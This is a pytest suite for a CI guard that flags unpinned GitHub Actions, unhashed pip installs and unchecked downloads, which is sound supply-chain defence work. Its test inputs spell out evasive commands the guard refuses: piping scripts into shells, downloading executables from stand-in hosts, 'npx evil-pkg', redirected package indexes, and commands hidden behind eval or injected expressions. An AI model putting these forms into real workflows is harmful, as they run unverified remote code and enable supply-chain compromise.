"""Every workflow runs only pinned third-party code (rust/ci/workflow_pins.py).

The first test is the guard the `guards` job runs on every pull request: it
reads this checkout's workflows, offline, and names each unpinned action,
pip install or download with its file, line, reason and fix. The rest feed
the guard synthetic workflows, near misses included, and drive the pin
script's parsing and rewriting with a fake upstream (no network).
"""
from __future__ import annotations

import io
import textwrap
import urllib.request
from pathlib import Path

import pytest

from rust.ci import workflow_pins as pins

SHA = "11d5960a326750d5838078e36cf38b85af677262"
OTHER_SHA = "0057852bfaa89a56745cba8c7296529d2fc39830"
DIGEST = "a" * 64
DIGEST_B = "b" * 64


def test_every_workflow_runs_only_pinned_code(monkeypatch):
    def offline(*args, **kwargs):
        raise AssertionError("the guard read the network")

    monkeypatch.setattr(urllib.request, "urlopen", offline)
    findings = pins.check()
    assert not findings, "unpinned code in a workflow:\n" + "\n".join(map(str, findings))


# --- synthetic workflows -----------------------------------------------------

def make_root(tmp_path: Path, steps: str, files: dict[str, str] | None = None, *, jobs: str | None = None,
              name: str = "ci.yml") -> Path:
    workflows = tmp_path / ".github" / "workflows"
    workflows.mkdir(parents=True, exist_ok=True)
    body = jobs if jobs is not None else "jobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n" + textwrap.indent(
        textwrap.dedent(steps), "      ")
    (workflows / name).write_text("on: push\n" + body, encoding="utf-8")
    for path, text in (files or {}).items():
        target = tmp_path / path
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(textwrap.dedent(text), encoding="utf-8")
    return tmp_path


def findings(root: Path, name: str = "ci.yml") -> list[pins.Finding]:
    return pins.check_workflow(root / ".github" / "workflows" / name, root)


def reasons(root: Path, name: str = "ci.yml") -> list[str]:
    return [finding.reason for finding in findings(root, name)]


HASHED = f"""\
    # a comment
    PyYAML==6.0.4 \\
        --hash=sha256:{DIGEST} \\
        --hash=sha256:{DIGEST_B}
    tzdata==2026.6 ; sys_platform == "win32" --hash=sha256:{DIGEST}
    """
GAP = "pytest==9.2.0\nmcp==2.2.0  # the SDK\n"


LOCAL_ACTION = {".github/actions/local/action.yml": """\
    name: local
    runs:
      using: composite
      steps:
        - shell: bash
          run: echo local
    """}


@pytest.mark.parametrize("uses", [
    "./.github/actions/local",
    f"actions/checkout@{SHA} # v4",
    f"github/codeql-action/init@{SHA} # v4",
    f'"actions/checkout@{SHA}" # v4',
])
def test_a_pinned_or_local_action_passes(tmp_path, uses):
    assert findings(make_root(tmp_path, f"- uses: {uses}\n", LOCAL_ACTION)) == []


@pytest.mark.parametrize(("step", "why"), [
    ("- uses: actions/checkout@main", "a branch or tag name"),
    ("- shell: bash\n  run: pip install requests", "names a package on the command line"),
    ("- uses: ./.github/actions/inner", "names no action.yml"),
])
def test_a_local_composite_action_is_read_like_a_workflow(tmp_path, step, why):
    action = "name: local\nruns:\n  using: composite\n  steps:\n" + textwrap.indent(step, "    ") + "\n"
    root = make_root(tmp_path, "- uses: ./.github/actions/local\n", {".github/actions/local/action.yml": action})
    found = findings(root)
    assert len(found) == 1 and why in found[0].reason and found[0].file == ".github/actions/local/action.yml", found


def test_a_local_action_without_an_action_file_is_refused(tmp_path):
    [finding] = findings(make_root(tmp_path, "- uses: ./.github/actions/missing\n"))
    assert "names no action.yml" in finding.reason and finding.line == 6


@pytest.mark.parametrize(("uses", "why"), [
    ("actions/checkout@v4", "a version tag"),
    ("actions/checkout@v4.1.2", "a version tag"),
    ("dtolnay/rust-toolchain@stable", "a branch or tag name"),
    ("actions/checkout@11d5960", "a short sha"),
    ("actions/checkout@" + "g" * 40, "not a lowercase hexadecimal commit sha"),
    ("actions/checkout@" + SHA.upper(), "not a lowercase hexadecimal commit sha"),
    (f"actions/checkout@{SHA}", "no trailing comment"),
    (f"docker://alpine@sha256:{DIGEST}", "runs a container image"),
    ("docker://alpine:3.20", "runs a container image"),
    ("checkout", "not an owner/repo@ref reference"),
])
def test_an_action_by_a_movable_or_unreadable_ref_is_refused(tmp_path, uses, why):
    found = findings(make_root(tmp_path, f"- uses: {uses}\n"))
    assert len(found) == 1 and why in found[0].reason
    assert found[0].line == 6 and found[0].file == ".github/workflows/ci.yml"
    assert found[0].fix


def test_a_reusable_workflow_must_be_pinned_too(tmp_path):
    jobs = ("jobs:\n"
            "  tagged:\n    uses: owner/repo/.github/workflows/x.yml@v1\n"
            f"  pinned:\n    uses: owner/repo/.github/workflows/x.yml@{SHA} # v1\n"
            "  local:\n    uses: ./.github/workflows/x.yml\n")
    found = findings(make_root(tmp_path, "", jobs=jobs))
    assert [(finding.line, "a version tag" in finding.reason) for finding in found] == [(4, True)]


def test_the_message_names_file_line_reason_and_fix(tmp_path):
    [finding] = findings(make_root(tmp_path, "- uses: actions/checkout@v4\n"))
    text = str(finding)
    assert text.startswith(".github/workflows/ci.yml:6: ")
    assert "write --action actions/checkout@v4" in text and "Fix:" in text


# --- pip ---------------------------------------------------------------------

def test_a_hash_checked_install_of_a_hashed_file_passes(tmp_path):
    root = make_root(tmp_path, "- run: 'python -m pip install --no-compile --require-hashes --only-binary=:all: -r req/h.txt'\n",
                     {"req/h.txt": HASHED})
    assert findings(root) == []


@pytest.mark.parametrize(("command", "why"), [
    ("python -m pip install -r req/h.txt", "without --require-hashes"),
    ("python -m pip install --require-hashes -r req/h.txt", "without --only-binary=:all:"),
    ("python -m pip install --require-hashes -r req/unhashed.txt", "pins pyyaml without a hash"),
    ("python -m pip install --require-hashes -r req/range.txt", "does not pin one version"),
    ("python -m pip install --require-hashes -r req/missing.txt", "does not exist"),
    ("python -m pip install --require-hashes --only-binary=:all: -r req/h.txt -r rust/ci/requirements-tests.txt", "mixes hashed"),
    ("python -m pip install --require-hashes -r rust/ci/requirements-tests.txt", "carry no hashes"),
    ("python -m pip install -r rust/ci/requirements-evals.txt", "does not pin one version"),
])
def test_a_requirement_file_install_that_is_not_fully_pinned_is_refused(tmp_path, command, why):
    root = make_root(tmp_path, f"- run: |\n    {command}\n", {
        "req/h.txt": HASHED, "req/unhashed.txt": "pyyaml==6.0.4\n", "req/range.txt": "psycopg>=3.3\n",
        "rust/ci/requirements-tests.txt": GAP, "rust/ci/requirements-evals.txt": "numpy>=2\n"})
    found = reasons(root)
    assert len(found) == 1 and why in found[0], found


def test_the_exact_pinned_gap_files_pass_unhashed_in_a_command_of_their_own(tmp_path):
    root = make_root(tmp_path, "- run: pip install -r rust/ci/requirements-tests.txt -r rust/ci/requirements-harness.txt\n",
                     {"rust/ci/requirements-tests.txt": GAP, "rust/ci/requirements-harness.txt": "numpy==2.4.6\n"})
    assert findings(root) == []


@pytest.mark.parametrize("command", [
    "pip install pyyaml",
    "pip3 install pyyaml",
    "pip3.11 install pyyaml",
    "python -m pip install pyyaml",
    "python3 -m pip install 'mcp==2.2.0'",
    "python3.11 -X utf8 -m pip install pyyaml",
    "py -m pip install pyyaml",
    "& $python -m pip install --no-compile httpx",
    "python -m pip install -U pip",
    "python -m pip install --upgrade pip",
    "pip install -e .",
    "sudo -E pip install pyyaml",
    "FOO=1 pip install pyyaml",
    "if ! pip install pyyaml; then exit 1; fi",
    'version="$(pip install pyyaml && echo ok)"',
    "pip install --index-url https://example.com/simple -r req/h.txt",
])
def test_every_pip_form_is_seen(tmp_path, command):
    root = make_root(tmp_path, f"- run: |\n    {command}\n", {"req/h.txt": HASHED})
    assert len(findings(root)) == 1, command


def test_a_pip_call_inside_a_multi_line_script_is_seen_at_its_line(tmp_path):
    steps = """\
    - name: Install
      shell: pwsh
      run: |
        $runtime = Join-Path $env:RUNNER_TEMP 'x'
        # pip install would be fine here
        python -m pip install `
          pyyaml
        if ($LASTEXITCODE -ne 0) { exit $LASTEXITCODE }
    """
    [finding] = findings(make_root(tmp_path, steps))
    assert finding.line == 11 and "'pyyaml'" in finding.reason


@pytest.mark.parametrize("command", [
    "# pip install pyyaml",
    'echo "pip install pyyaml"',
    "echo pip install pyyaml",
    "Write-Host 'run pip install pyyaml'",
    "throw 'run `pip install -r x` first'",
    "printf '%s\\n' 'python -m pip install x'",
    "python -m pip list",
    "pip --version",
    "pip freeze > frozen.txt",
    "npm ci",
    "cargo build --locked -j 4",
    "cargo nextest run --locked --profile ci",
    "python -m pytest -q tests/test_pip_install.py",
    "gh api repos/owner/repo/actions/runs",
    "gh api -X GET repos/owner/repo/commits",
    "curl --fail http://127.0.0.1:8765/health",
    "Invoke-WebRequest http://localhost:8080/api/health -UseBasicParsing",
    "curl -s http://[::1]:9/v1",
])
def test_near_misses_are_not_flagged(tmp_path, command):
    assert findings(make_root(tmp_path, f"- run: |\n    {command}\n")) == []



def shell_step(command: str, shell: str | None = None, directory: str | None = None) -> str:
    return ("- name: s\n" + (f"  shell: {shell}\n" if shell else "")
            + (f"  working-directory: {directory}\n" if directory else "")
            + "  run: |\n" + textwrap.indent(command, "    ") + "\n")


GAP_FILES = {"rust/ci/requirements-tests.txt": GAP, "rust/ci/requirements-x.txt": HASHED}


# Every way the reviews found to run pip, a download or an installer that a
# reader splitting lines on whitespace missed; each must be refused.
@pytest.mark.parametrize(("command", "shell"), [
    ("py -3 -m pip install requests", None),
    ("py -3.11 -m pip install requests", None),
    ("python -um pip install requests", None),
    ("python -Im pip install requests", None),
    ("python -mpip install requests", None),
    ("python -m pip.__main__ install requests", None),
    ("pip --proxy http://proxy.example:8080 install requests", None),
    ("pip --timeout 60 install requests", None),
    ("pip --python /usr/bin/python3 install requests", None),
    ('ARGS="install requests"\npip $ARGS', None),
    ("pip ${{ matrix.opt }} install requests", None),
    ("${{ matrix.pip }} install requests", None),
    ("pip config set global.index-url https://index.example/simple", None),
    ("echo `pip install requests`", None),
    ('echo "$(pip install requests)"', None),
    ("x=1#; pip install requests", None),
    ("echo 'start\n'; pip install requests; echo '\nend'", None),
    ("bash -c 'pip install requests'", None),
    ('sh -ec "pip install requests"', None),
    ("pwsh -Command 'pip install requests'", None),
    ('eval "pip install requests"', None),
    ("trap 'pip install requests' EXIT", None),
    ("bash <<'EOF'\npip install requests\nEOF", None),
    # a nested script built from a variable is refused even when it looks harmless
    ('bash -c "$SCRIPT"', None),
    ('eval "echo $VERSION"', None),
    ("pwsh -Command $script", None),
    ("bash <<EOF\necho $HOME\nEOF", None),
    ("cmd /c pip install requests", "pwsh"),
    ('Invoke-Expression "pip install requests"', "pwsh"),
    ("$out = python -m pip install requests", "pwsh"),
    ("timeout 600 pip install requests", None),
    ("xargs pip install < list.txt", None),
    ("nice -n 10 pip install requests", None),
    ("sudo -u root pip install requests", None),
    ("env -u FOO pip install requests", None),
    ("export PIP_INDEX_URL=https://index.example/simple", None),
    ("PIP_INDEX_URL=https://index.example/simple pip install -r rust/ci/requirements-tests.txt", None),
    ("$env:PIP_INDEX_URL = 'https://index.example/simple'", "pwsh"),
    ('echo "PIP_EXTRA_INDEX_URL=https://index.example/simple" >> "$GITHUB_ENV"', None),
    ("cp ci-pip.conf ~/.config/pip/pip.conf", None),
    ("uvx ruff check", None),
    ("uv sync", None),
    ("python -m pipx run black .", None),
    ("(New-Object Net.WebClient).DownloadFile('https://example.com/x.exe', 'x.exe')", "pwsh"),
    ("python -c \"import urllib.request as u; u.urlretrieve('https://example.com/x', 'x')\"", None),
    ("npx evil-pkg", "/bin/bash -e {0}"),
    ("cargo install tool", "/bin/bash -e {0}"),
    ("p^ip install requests", "cmd"),
    ("pip install -r /tmp/requirements-x.txt", None),
    ("pip install -r rust/../../outside.txt", None),
    ("cd rust\npip install -r ci/requirements-tests.txt", None),
])
def test_a_pip_call_download_or_installer_in_any_shell_form_is_refused(tmp_path, command, shell):
    assert findings(make_root(tmp_path, shell_step(command, shell), GAP_FILES)), command


# The legitimate forms a stricter reader must still pass.
@pytest.mark.parametrize(("command", "shell", "directory"), [
    ('python -m pip install --require-hashes --only-binary=:all: -r rust/ci/requirements-x.txt > "$RUNNER_TEMP/pip.log" 2>&1', None, None),
    ("python -m pip install --require-hashes --only-binary=:all: -r rust/ci/requirements-x.txt 2>&1 | tee pip.log", None, None),
    ("python -m pip install --require-hashes --only-binary=:all: -r rust/ci/requirements-x.txt *> pip.log", "pwsh", None),
    ("python -m pip install --require-hashes --only-binary=:all: -rrust/ci/requirements-x.txt", None, None),
    ("python -m pip install --require-hashes --only-binary=:all: --requirement=rust/ci/requirements-x.txt", None, None),
    ("python -m pip install --require-hashes --only-binary=:all: --requirement rust/ci/requirements-x.txt", None, None),
    ("pip install -r ../rust/ci/requirements-tests.txt", None, "rust"),
    ("python -m pip install --require-hashes --only-binary :all: \\\n  -r rust/ci/requirements-x.txt", None, None),
    ("$python = Join-Path $env:RUNNER_TEMP 'venv/bin/python'\n"
     "& $python -m pip install --no-compile --require-hashes --only-binary=:all: -r rust/ci/requirements-x.txt\n"
     "if ($LASTEXITCODE -ne 0) { exit $LASTEXITCODE }", "pwsh", None),
    ("timeout 600 cargo test --locked", None, None),
    ("sudo chown -R 10001:10001 \"$RUNNER_TEMP/x\"", None, None),
    ("trap 'sudo chown -R \"$(id -u)\" \"$RUNNER_TEMP/x\"' EXIT", None, None),
    ("bash -c 'echo \"$BASH_VERSION\"'", None, None),
    ("cat > \"$RUNNER_TEMP/notes.yml\" <<'YAML'\nrun: pip install requests\nYAML\necho done", None, None),
    ("echo '$(pip install requests)'", None, None),
    ("Write-Host \"run `pip install` by hand\"", "pwsh", None),
    ("$rows = @(${{ matrix.rows }})", "pwsh", None),
    ("grep -q x <<<\"$files\"", None, None),
    ("diff <(sort a) <(sort b)", None, None),
])
def test_the_legitimate_forms_a_stricter_reader_must_still_pass(tmp_path, command, shell, directory):
    assert findings(make_root(tmp_path, shell_step(command, shell, directory), GAP_FILES)) == [], command


@pytest.mark.parametrize("text", [f"pytest==9.2.0 --hash=sha256:{DIGEST}\n",
                                  'pytest==9.2.0 ; python_version >= "3" -i https://index.example/simple\n'])
def test_a_gap_file_with_a_hash_or_an_option_is_refused(tmp_path, text):
    root = make_root(tmp_path, "- run: pip install -r rust/ci/requirements-tests.txt\n",
                     {"rust/ci/requirements-tests.txt": text})
    assert findings(root)


@pytest.mark.parametrize(("where", "refused"), [
    ("step", True), ("job", True), ("workflow", True), ("allowed", False)])
def test_pip_configuration_in_env_is_refused(tmp_path, where, refused):
    key = "PIP_DISABLE_PIP_VERSION_CHECK" if where == "allowed" else "PIP_INDEX_URL"
    step = "      - run: echo hi\n" + (f"        env:\n          {key}: x\n" if where in ("step", "allowed") else "")
    job_env = f"    env:\n      {key}: x\n" if where == "job" else ""
    top = f"env:\n  {key}: x\n" if where == "workflow" else ""
    jobs = top + "jobs:\n  build:\n    runs-on: ubuntu-latest\n" + job_env + "    steps:\n" + step
    assert bool(findings(make_root(tmp_path, "", jobs=jobs))) == refused

# --- other installers and fetches --------------------------------------------

@pytest.mark.parametrize(("command", "why"), [
    ("npx prettier --check .", "`npx`"),
    ("npm install left-pad", "`npm install`"),
    ("cargo install cargo-nextest --locked", "`cargo install`"),
    ("go install example.com/tool@latest", "`go` is not a command this guard recognises"),
    ("git clone https://github.com/owner/repo", "`git clone`"),
    ("uv pip install pyyaml", "`uv` is not a command this guard recognises"),
    ("pipx run black .", "`pipx`"),
    ("curl -sSf https://example.com/install.sh > install.sh", "`curl` downloads"),
    ("wget https://example.com/tool.tgz", "`wget` downloads"),
    ("Invoke-WebRequest 'https://example.com/tool.zip' -OutFile x.zip", "`invoke-webrequest` downloads"),
    ("gh release download v1 --pattern x", "`gh release`"),
    ("gh api -X POST repos/o/r/issues -f title=x", "`gh api` with a method"),
    ("gh api repos/o/r/issues -f title=x", "`gh api` with a method"),
    ("git fetch origin master", "`git fetch`"),
    ("docker pull alpine:3.20", "`docker pull`"),
])
def test_a_moving_installer_or_unlisted_fetch_is_refused(tmp_path, command, why):
    found = reasons(make_root(tmp_path, f"- run: |\n    {command}\n"))
    assert len(found) == 1 and why in found[0], found


NEXTEST_STEP = """\
- name: Install pinned nextest in the runner temporary directory
  shell: pwsh
  run: |
    curl --fail --location --output $archive 'https://get.nexte.st/0.9.146/windows'
    {check}
"""


def nextest_root(tmp_path, check: str) -> Path:
    jobs = "jobs:\n  rust:\n    runs-on: ubuntu-latest\n    steps:\n" + textwrap.indent(
        NEXTEST_STEP.format(check=check), "      ")
    return make_root(tmp_path, "", jobs=jobs, name="rust.yml")


def test_a_listed_download_passes_only_with_its_digests_checked(tmp_path):
    windows, linux = pins.NEXTEST_SHA256
    good = (f"if ((Get-FileHash -Algorithm SHA256 -LiteralPath $archive).Hash -ne '{windows}') {{ throw 'x' }}"
            f"\n    Expand-Archive -LiteralPath $archive -DestinationPath $root  # linux: {linux}")
    assert findings(nextest_root(tmp_path, good), "rust.yml") == []


@pytest.mark.parametrize("check", [
    "Expand-Archive $archive",
    f"# '{pins.NEXTEST_SHA256[0]}' {pins.NEXTEST_SHA256[1]} written but never checked",
    # the digests only in a comment, or the check after the archive is used
    f"Expand-Archive $archive\n    if ((Get-FileHash $archive).Hash -ne '{pins.NEXTEST_SHA256[0]}') {{ throw 'x' }}",
    # a digest FETCHES does not list, or a mismatch that does not stop the step
    f"if ((Get-FileHash $archive).Hash -ne '{'c' * 64}') {{ throw 'x' }}",
    f"if ((Get-FileHash $archive).Hash -ne '{pins.NEXTEST_SHA256[0]}') {{ Write-Warning 'x' }}",
    f"if ((Get-FileHash $archive).Hash -eq '{pins.NEXTEST_SHA256[0]}') {{ throw 'x' }}",
    f"Get-FileHash $other\n    if ((Get-FileHash $other).Hash -ne '{pins.NEXTEST_SHA256[0]}') {{ throw 'x' }}",
])
def test_a_listed_download_without_its_check_is_refused(tmp_path, check):
    [finding] = findings(nextest_root(tmp_path, check), "rust.yml")
    assert "does not check $archive against the sha256 FETCHES lists for its URL" in finding.reason


def test_a_download_in_a_step_fetches_does_not_list_is_refused(tmp_path):
    windows, linux = pins.NEXTEST_SHA256
    steps = NEXTEST_STEP.replace("Install pinned nextest", "Install nextest").format(
        check=f"Get-FileHash $archive '{windows}' '{linux}'")
    jobs = "jobs:\n  rust:\n    runs-on: ubuntu-latest\n    steps:\n" + textwrap.indent(steps, "      ")
    [finding] = findings(make_root(tmp_path, "", jobs=jobs, name="rust.yml"), "rust.yml")
    assert "FETCHES does not list" in finding.reason


def test_a_python_step_that_mentions_pip_is_refused(tmp_path):
    steps = "- shell: python\n  run: |\n    import subprocess\n    subprocess.run(['pip', 'install', 'x'])\n"
    assert "imports 'subprocess'" in reasons(make_root(tmp_path, steps))[0]


def test_an_unparseable_line_with_pip_is_refused(tmp_path):
    assert "cannot be split" in reasons(make_root(tmp_path, "- run: |\n    pip install 'unclosed\n"))[0]


# --- an unhashed install never replaces a hashed one ---------------------------

def versions_root(tmp_path, job: str, mcp: str, harness: str, *, order=("mcp", "harness"),
                  environment: str = "python") -> Path:
    commands = {
        "mcp": f"{environment} -m pip install --require-hashes --only-binary=:all: -r rust/ci/requirements-mcp.txt",
        "harness": f"{environment if order == ('mcp', 'harness') else 'python'} -m pip install "
                   "-r rust/ci/requirements-harness.txt",
    }
    steps = "".join(f"      - run: '{commands[name]}'\n" for name in order)
    jobs = f"jobs:\n  {job}:\n    runs-on: ubuntu-latest\n    steps:\n" + steps
    return make_root(tmp_path, "", jobs=jobs, name="rust.yml", files={
        "rust/ci/requirements-mcp.txt": f"cryptography=={mcp} --hash=sha256:{DIGEST}\n",
        "rust/ci/requirements-harness.txt": f"cryptography=={harness}\n",
    })


def test_the_one_named_replacement_passes(tmp_path):
    assert findings(versions_root(tmp_path, "stress", "51.0.1", "51.0.0"), "rust.yml") == []


@pytest.mark.parametrize(("job", "mcp", "harness"), [
    ("parity-checks", "51.0.1", "51.0.0"),  # the same pair in another job
    ("stress", "51.0.2", "51.0.0"),  # a third version in the hashed file
    ("stress", "51.0.1", "50.0.2"),  # a third version in the gap file
])
def test_any_other_replacement_is_refused(tmp_path, job, mcp, harness):
    [finding] = findings(versions_root(tmp_path, job, mcp, harness), "rust.yml")
    assert "so the unhashed version replaces it" in finding.reason
    if job == "stress":
        assert "REPLACEMENTS allows only" in finding.reason


def test_a_hashed_install_after_an_unhashed_one_may_change_a_version(tmp_path):
    # The parity shards install the ONNX fixture's older onnxruntime after
    # requirements-harness.txt: the hashed file wins, which is the point.
    root = versions_root(tmp_path, "parity-checks", "51.0.1", "51.0.0", order=("harness", "mcp"))
    assert findings(root, "rust.yml") == []


def test_a_separate_python_environment_is_kept_apart(tmp_path):
    jobs = ("jobs:\n  rust:\n    runs-on: ubuntu-latest\n    steps:\n"
            "      - run: 'python -m pip install --require-hashes --only-binary=:all: -r rust/ci/requirements-mcp.txt'\n"
            "      - shell: pwsh\n        run: |\n"
            "          $python = Join-Path $env:RUNNER_TEMP 'venv/bin/python'\n"
            "          & $python -m pip install -r rust/ci/requirements-harness.txt\n")
    root = make_root(tmp_path, "", jobs=jobs, name="rust.yml", files={
        "rust/ci/requirements-mcp.txt": f"cryptography==51.0.1 --hash=sha256:{DIGEST}\n",
        "rust/ci/requirements-harness.txt": "cryptography==51.0.0\n"})
    assert findings(root, "rust.yml") == []


def test_a_replacement_no_install_needs_is_reported_stale(tmp_path):
    root = versions_root(tmp_path, "stress", "51.0.0", "51.0.0")
    stale = [finding for finding in pins.check(root) if "REPLACEMENTS" in finding.reason]
    assert len(stale) == 1 and "no install needs any more" in stale[0].reason


# --- every command word is recognised, with its own argument rule -------------

def fetch_root(tmp_path: Path, name: str, job: str, step: str, command: str) -> Path:
    jobs = (f"jobs:\n  {job}:\n    runs-on: ubuntu-latest\n    steps:\n      - name: {step}\n        run: |\n"
            + textwrap.indent(command, "          ") + "\n")
    return make_root(tmp_path, "", jobs=jobs, name=name)


# Forms that run unpinned code, each refused. A command is accepted only by
# name, so an unlisted tool, a listed one hidden behind an option or a
# wrapper, and a shell or interpreter with no script the guard can read all
# fail; so does a variable, a ${{ }} expression or a .NET member naming what
# runs.
@pytest.mark.parametrize(("command", "shell"), [
    # options before a subcommand
    ("git -C vendor clone https://github.com/o/r", None),
    ("git -c protocol.version=2 fetch https://example.com/x.git", None),
    ("git -c url.https://example.com/.insteadOf=https://github.com/ status", None),
    ("git -c 'credential.helper=!sh -c x' status", None),
    ("git --exec-path=/tmp status", None),
    ("cargo +stable install tool", None),
    ("cargo -q install tool", None),
    ("cargo --config 'source.crates-io.replace-with=\"x\"' build --locked", None),
    ("docker -H tcp://example.com:2375 run alpine", None),
    ("gh --repo o/r release download v1", None),
    ("npm --prefix web install left-pad", None),
    ("rustup toolchain install nightly", None),
    ("rustup target add wasm32-unknown-unknown", None),
    # shells and interpreters whose script the guard cannot read
    ("bash -o pipefail -c 'pip install requests'", None),
    ("bash -O extglob -c 'pip install requests'", None),
    ("powershell -NoProfile 'pip install requests'", "pwsh"),
    ("pwsh -CommandWithArgs 'pip install requests'", "pwsh"),
    ("pwsh -NoProfile -Command -", "pwsh"),
    ("cat install.sh | sh", None),
    ("echo 'pip install requests' | bash", None),
    ("cat tool.py | python", None),
    ("python -", None),
    ("sh -s < install.sh", None),
    ("bash <(cat install.sh)", None),
    ("source <(cat env.sh)", None),
    (". <(cat env.sh)", None),
    ("ls | xargs sh", None),
    ("xargs -I{} sh -c 'pip install {}' < list.txt", None),
    ("bash /dev/stdin < install.sh", None),
    ("python -c 'import subprocess; subprocess.run([\"pip\", \"install\", \"x\"])'", None),
    ("python -c 'exec(open(\"x\").read())'", None),
    ("python - <<'EOF'\nimport urllib.request\nEOF", None),
    ("python -m pipdeptree", None),
    ("python -m venv --upgrade-deps .venv", None),
    # ${{ }} expressions Actions puts into the script before it runs
    ("'${{ inputs.tool }}' install x", None),
    ("bash -c '${{ inputs.script }}'", None),
    ("eval '${{ inputs.script }}'", None),
    ("${{ inputs.script }}", None),
    ("& '${{ inputs.tool }}' x", "pwsh"),
    # tools no rule lists, or hidden behind a wrapper or quoting
    ("aria2c https://example.com/tool.tgz", None),
    ("node -e \"fetch('https://example.com/x')\"", None),
    ("deno run https://example.com/x.ts", None),
    ("flock /tmp/lock npx evil-pkg", None),
    ("retry curl https://example.com/x", None),
    ("sudo -u root aria2c https://example.com/x", None),
    ("sudo -i", None),
    ("env -S 'pip install requests'", None),
    ("$'pip' install requests", None),
    ("$'\\x70ip' install requests", None),
    ("Start-Process aria2c", "pwsh"),
    ("[scriptblock]::Create('pip install requests').Invoke()", "pwsh"),
    ("$client = [System.Net.WebClient]::new()", "pwsh"),
    ("$block = { pip install requests }\n$block.Invoke()", "pwsh"),
    ("Get-ChildItem | ForEach-Object -MemberName Invoke", "pwsh"),
    ("tar -xzf x.tgz --to-command='sh -c x'", None),
    # a command named by a variable
    ("$x = 'npx'\n& $x version", "pwsh"),
    ("& $tool rust/ci/a.py", "pwsh"),
    ("$py = Join-Path $env:RUNNER_TEMP 'python'\n$py = 'npx'\n& $py version", "pwsh"),
    ("$py = Join-Path $env:RUNNER_TEMP 'python'\n& $py -c 'print(1)'", "pwsh"),
    ("& $env:OTHER_PYTHON rust/ci/a.py", "pwsh"),
    ("$py = Join-Path $env:HOME 'python'\n& $py rust/ci/a.py", "pwsh"),
    ("& $py rust/ci/a.py\n$py = Join-Path $env:RUNNER_TEMP 'python'", "pwsh"),
    ("TOOL=npx\n$TOOL version", None),
    # substitutions the shell runs inside expanded text, and names that hide a command
    ("cat <<EOF\n$(curl -s https://example.com/x)\nEOF", None),
    ("echo \"${X:-$(curl -s https://example.com/x)}\"", None),
    ("echo $(( $(curl -s https://example.com/x) ))", None),
    ("pip() { echo hidden; }\npip install requests", None),
    ("bash /tmp/install.sh", None),
    ("python /tmp/tool.py", None),
    ("sort --compress-program=gzip big.txt", None),
    # pip settings in any case, and an unscannable script
    ("$env:pip_index_url = 'https://index.example/simple'", "pwsh"),
    ("export pip_index_url=https://index.example/simple", None),
    ("echo 'unclosed", None),
])
def test_every_command_runs_only_by_a_rule_this_guard_reads(tmp_path, command, shell):
    assert findings(make_root(tmp_path, shell_step(command, shell), GAP_FILES)), command


# The near misses: legitimate forms the command rules must keep passing.
@pytest.mark.parametrize(("command", "shell"), [
    ("git -C rust status --porcelain", None),
    ("git --no-pager diff --name-only HEAD", None),
    ("cargo +stable build --locked", None),
    ("cargo -q build --locked", None),
    ("bash -o pipefail -c 'echo ok'", None),
    ("bash -e ops/ci_tests.sh", None),
    ("bash ops/ci_tests.sh", None),
    ("sh -c 'echo \"$1\"' sh x", None),
    ("pwsh -NoProfile -File ops/x.ps1", "pwsh"),
    ("powershell -NoProfile -Command 'Write-Host ok'", "pwsh"),
    ("source ops/env.sh", None),
    ("which pip", None),
    ("command -v pip", None),
    ("Get-Command pip -ErrorAction SilentlyContinue", "pwsh"),
    ("grep -n pip requirements.txt", None),
    ("pip cache purge", None),
    ("pip uninstall -y foo", None),
    ("pip hash dist/x.whl", None),
    ("python ops/pip_report.py", None),
    ("python -m venv --system-site-packages .venv", None),
    ("python -m rust.ci.docs_scope ci", None),
    ("python -c 'import shutil; print(shutil.disk_usage(\".\").free)'", None),
    ("python - <<'EOF'\nimport sys\nprint(sys.executable)\nEOF", None),
    ("rustup toolchain list", None),
    ("rustup toolchain uninstall 1.80.0", None),
    ("cleanup() {\n  rm -rf out\n}\ntrap cleanup EXIT", None),
    ("case \"$EVENT\" in\n  push) echo p ;;\n  *) exit 0 ;;\nesac", None),
    ("for tag in 18 19; do echo \"$tag\"; done", None),
    ("$week = [System.Globalization.ISOWeek]::GetWeekOfYear([DateTime]::UtcNow)", "pwsh"),
    ("$py = Join-Path $env:RUNNER_TEMP 'venv'\n$python = Join-Path $py $(if ($IsWindows) { 'Scripts/python.exe' } else { 'bin/python' })\n& $python rust/ci/a.py", "pwsh"),
    ("$binary = Join-Path $env:GITHUB_WORKSPACE ('rust/target/debug/pseudolife-stdio' + $(if ($IsWindows) { '.exe' } else { '' }))\n& $binary version", "pwsh"),
    ("rust/target/release/pseudolife-stdio --version", None),
    ("tar -xzf x.tgz -C out", None),
    ("$env:PIP_DISABLE_PIP_VERSION_CHECK = '1'", "pwsh"),
    ("cat <<EOF\nhome $HOME, $(date)\nEOF", None),
    ("echo \"${LEG:-both}\"", None),
    ("echo $(( 1 + 2 ))", None),
    ("grep -rn --exclude-dir=scripts pip .", None),
    (". ops/env.sh", None),
])
def test_the_command_rules_keep_the_legitimate_forms(tmp_path, command, shell):
    assert findings(make_root(tmp_path, shell_step(command, shell), GAP_FILES)) == [], command


@pytest.mark.parametrize(("name", "job", "step", "command", "refused"), [
    ("ci.yml", "scope", "Classify the change", "git fetch --no-tags --depth=1 origin refs/heads/master", False),
    ("ci.yml", "scope", "Classify the change", "git fetch https://example.com/x.git", True),
    ("ci.yml", "scope", "Classify the change", "git fetch --upload-pack=x origin", True),
    ("hosted-acceptance.yml", "acceptance", "Fetch observation tooling anonymously",
     'git -c credential.helper= fetch --quiet --depth=1 "https://github.com/${GITHUB_REPOSITORY}.git" "$GITHUB_SHA"',
     False),
    ("hosted-acceptance.yml", "acceptance", "Fetch observation tooling anonymously",
     'git -c credential.helper= fetch --quiet https://example.com/x.git', True),
    ("release.yml", "pg-image-build", "Check the pg image keeps the banks' collation libraries",
     'candidate="ghcr.io/${OWNER_LC}/pseudolife-pg@${DIGEST}"\ndocker pull "$candidate"', False),
    ("release.yml", "pg-image-build", "Check the pg image keeps the banks' collation libraries",
     "docker pull example.com/x:latest", True),
    ("release.yml", "pg-image-build", "Check the pg image keeps the banks' collation libraries",
     'image="ghcr.io/${OWNER_LC}/pseudolife-pg:18"\nimage=example.com/x\ndocker pull "$image"', True),
    ("release.yml", "pg-image-build", "Check the pg image keeps the banks' collation libraries",
     'docker pull "$UNSET_IMAGE"', True),
])
def test_a_listed_fetch_reads_only_the_source_fetches_names(tmp_path, name, job, step, command, refused):
    root = fetch_root(tmp_path, name, job, step, command)
    assert bool(findings(root, name)) == refused, command


